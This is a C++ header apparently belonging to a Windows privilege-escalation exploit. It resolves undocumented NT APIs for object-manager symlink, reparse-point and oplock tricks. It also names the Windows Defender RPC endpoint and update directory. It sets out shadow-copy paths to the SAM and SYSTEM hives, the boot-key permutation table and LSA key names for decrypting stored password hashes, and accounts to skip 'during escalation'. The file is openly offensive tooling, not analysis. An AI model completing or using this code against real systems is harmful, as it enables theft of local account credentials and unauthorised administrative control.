#pragma once

#define WIN32_LEAN_AND_MEAN
#define _CRT_SECURE_NO_WARNINGS

#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <bcrypt.h>
#include <wincrypt.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "crypt32.lib")

// ---------------------------------------------------------------------------
// Logging macros — Process Explorer style
// ---------------------------------------------------------------------------

#define LOG(fmt, ...) \
    do { \
        SYSTEMTIME _st; GetLocalTime(&_st); \
        printf("[%02d:%02d:%02d.%03d] " fmt "\n", \
            _st.wHour, _st.wMinute, _st.wSecond, _st.wMilliseconds, \
            ##__VA_ARGS__); \
    } while(0)

#define LOG_OK(fmt, ...)    LOG("[+] " fmt, ##__VA_ARGS__)
#define LOG_INFO(fmt, ...)  LOG("[*] " fmt, ##__VA_ARGS__)
#define LOG_WARN(fmt, ...)  LOG("[!] " fmt, ##__VA_ARGS__)
#define LOG_ERR(fmt, ...)   LOG("[-] " fmt, ##__VA_ARGS__)
#define LOG_HEX(label, buf, len) \
    do { \
        printf("    %s: ", label); \
        for (DWORD _i = 0; _i < (DWORD)(len); _i++) \
            printf("%02X", ((BYTE*)(buf))[_i]); \
        printf("\n"); \
    } while(0)

// ---------------------------------------------------------------------------
// NT status helpers
// ---------------------------------------------------------------------------

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)  (((NTSTATUS)(Status)) >= 0)
#endif

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef STATUS_MORE_ENTRIES
#define STATUS_MORE_ENTRIES     ((NTSTATUS)0x00000105L)
#endif
#ifndef STATUS_NO_MORE_ENTRIES
#define STATUS_NO_MORE_ENTRIES  ((NTSTATUS)0x8000001AL)
#endif
#ifndef STATUS_BUFFER_TOO_SMALL
#define STATUS_BUFFER_TOO_SMALL ((NTSTATUS)0xC0000023L)
#endif

// ---------------------------------------------------------------------------
// NT structures not in winternl.h
// ---------------------------------------------------------------------------

typedef struct _OBJECT_DIRECTORY_INFORMATION {
    UNICODE_STRING Name;
    UNICODE_STRING TypeName;
} OBJECT_DIRECTORY_INFORMATION, *POBJECT_DIRECTORY_INFORMATION;

#ifndef OBJ_CASE_INSENSITIVE
#define OBJ_CASE_INSENSITIVE 0x00000040
#endif

#ifndef DIRECTORY_QUERY
#define DIRECTORY_QUERY         0x0001
#endif
#ifndef DIRECTORY_TRAVERSE
#define DIRECTORY_TRAVERSE      0x0002
#endif
#ifndef SYMBOLIC_LINK_ALL_ACCESS
#define SYMBOLIC_LINK_ALL_ACCESS (STANDARD_RIGHTS_REQUIRED | 0x0001)
#endif

// Reparse point constants
#ifndef IO_REPARSE_TAG_MOUNT_POINT
#define IO_REPARSE_TAG_MOUNT_POINT 0xA0000003
#endif

typedef struct _REPARSE_MOUNT_POINT_BUFFER {
    DWORD  ReparseTag;
    WORD   ReparseDataLength;
    WORD   Reserved;
    WORD   SubstituteNameOffset;
    WORD   SubstituteNameLength;
    WORD   PrintNameOffset;
    WORD   PrintNameLength;
    WCHAR  PathBuffer[1];
} REPARSE_MOUNT_POINT_BUFFER, *PREPARSE_MOUNT_POINT_BUFFER;

#ifndef FSCTL_SET_REPARSE_POINT
#define FSCTL_SET_REPARSE_POINT 0x000900A4
#endif

// Oplock constants
#ifndef FSCTL_REQUEST_BATCH_OPLOCK
#define FSCTL_REQUEST_BATCH_OPLOCK 0x00090008
#endif

// ---------------------------------------------------------------------------
// NT API function typedefs — resolved at runtime via GetProcAddress(ntdll)
// ---------------------------------------------------------------------------

typedef NTSTATUS(NTAPI* fnNtOpenDirectoryObject)(
    PHANDLE DirectoryHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes
);

typedef NTSTATUS(NTAPI* fnNtQueryDirectoryObject)(
    HANDLE DirectoryHandle,
    PVOID Buffer,
    ULONG Length,
    BOOLEAN ReturnSingleEntry,
    BOOLEAN RestartScan,
    PULONG Context,
    PULONG ReturnLength
);

typedef NTSTATUS(NTAPI* fnNtCreateSymbolicLinkObject)(
    PHANDLE LinkHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PUNICODE_STRING LinkTarget
);

// NtCreateDirectoryObjectEx — required for cross-namespace obj-mgr trick
// (upstream BlueHammer commit bed154d). The Ex variant accepts a
// ShadowDirectoryHandle and Flags.
typedef NTSTATUS(NTAPI* fnNtCreateDirectoryObjectEx)(
    PHANDLE             DirectoryHandle,
    ACCESS_MASK         DesiredAccess,
    POBJECT_ATTRIBUTES  ObjectAttributes,
    HANDLE              ShadowDirectoryHandle,
    ULONG               Flags
);

typedef NTSTATUS(NTAPI* fnNtOpenSymbolicLinkObject)(
    PHANDLE LinkHandle,
    ACCESS_MASK DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes
);

typedef NTSTATUS(NTAPI* fnNtClose)(
    HANDLE Handle
);

typedef NTSTATUS(NTAPI* fnRtlDosPathNameToNtPathName_U)(
    PCWSTR DosFileName,
    PUNICODE_STRING NtFileName,
    PWSTR* FilePart,
    PVOID Reserved
);

typedef VOID(NTAPI* fnRtlInitUnicodeString)(
    PUNICODE_STRING DestinationString,
    PCWSTR SourceString
);

// ---------------------------------------------------------------------------
// Global NT API pointers — initialized by InitNtApis()
// ---------------------------------------------------------------------------

struct NtApis {
    fnNtOpenDirectoryObject         NtOpenDirectoryObject;
    fnNtQueryDirectoryObject        NtQueryDirectoryObject;
    fnNtCreateSymbolicLinkObject    NtCreateSymbolicLinkObject;
    fnNtOpenSymbolicLinkObject      NtOpenSymbolicLinkObject;
    fnNtCreateDirectoryObjectEx     NtCreateDirectoryObjectEx;
    fnNtClose                       NtClose;
    fnRtlDosPathNameToNtPathName_U  RtlDosPathNameToNtPathName_U;
    fnRtlInitUnicodeString          RtlInitUnicodeString;
};

extern NtApis g_Nt;

// Initialize all NT API function pointers. Returns FALSE on failure.
BOOL InitNtApis();

// ---------------------------------------------------------------------------
// Shared constants
// ---------------------------------------------------------------------------

// Windows Defender RPC interface UUID
// {c503f532-443a-4c69-8300-ccd1fbdb3839}
static const GUID WINDEFEND_RPC_UUID = {
    0xc503f532, 0x443a, 0x4c69,
    { 0x83, 0x00, 0xcc, 0xd1, 0xfb, 0xdb, 0x38, 0x39 }
};

// RPC binding string for local Defender service
static const WCHAR RPC_BINDING_STR[] =
    L"ncalrpc:[IMpService77BDAF73-B396-481F-9042-AD358843EC24]";

// Defender update directory base
static const WCHAR WD_UPDATE_BASE[] =
    L"C:\\ProgramData\\Microsoft\\Windows Defender\\Definition Updates";

// Update download URL
static const WCHAR UPDATE_URL[] =
    L"https://go.microsoft.com/fwlink/?LinkID=121721&arch=x64";

// Object manager device directory
static const WCHAR DEVICE_DIR[] = L"\\Device";

// VSS device prefix
static const WCHAR VSS_PREFIX[] = L"HarddiskVolumeShadowCopy";

// SAM hive relative path under VSS volume
static const WCHAR SAM_REL_PATH[] = L"\\Windows\\System32\\config\\SAM";
static const WCHAR SYSTEM_REL_PATH[] = L"\\Windows\\System32\\config\\SYSTEM";

// Boot key permutation table
static const BYTE BOOT_KEY_PERM[] = {
    0x08, 0x05, 0x04, 0x02, 0x0b, 0x09, 0x0d, 0x03,
    0x00, 0x06, 0x01, 0x0c, 0x0e, 0x0a, 0x0f, 0x07
};

// SAM registry paths
static const WCHAR SAM_USERS_PATH[] = L"SAM\\Domains\\Account\\Users";
static const WCHAR SAM_DOMAIN_PATH[] = L"SAM\\Domains\\Account";

// Boot key source keys in SYSTEM hive
static const WCHAR* BOOT_KEY_SOURCES[] = {
    L"ControlSet001\\Control\\Lsa\\JD",
    L"ControlSet001\\Control\\Lsa\\Skew1",
    L"ControlSet001\\Control\\Lsa\\GBG",
    L"ControlSet001\\Control\\Lsa\\Data"
};

// Accounts to skip during escalation
static const WCHAR* SKIP_ACCOUNTS[] = {
    L"WDATPUpdater",
    L"DefaultAccount",
    L"Guest",
    L"WDAGUtilityAccount",
    NULL
};

// ---------------------------------------------------------------------------
// Shared helper: UNICODE_STRING init with OBJECT_ATTRIBUTES
// ---------------------------------------------------------------------------

inline void InitObjAttr(
    POBJECT_ATTRIBUTES oa,
    PUNICODE_STRING name,
    PCWSTR nameStr,
    HANDLE root = NULL
) {
    g_Nt.RtlInitUnicodeString(name, nameStr);
    memset(oa, 0, sizeof(OBJECT_ATTRIBUTES));
    oa->Length = sizeof(OBJECT_ATTRIBUTES);
    oa->ObjectName = name;
    oa->Attributes = OBJ_CASE_INSENSITIVE;
    oa->RootDirectory = root;
}
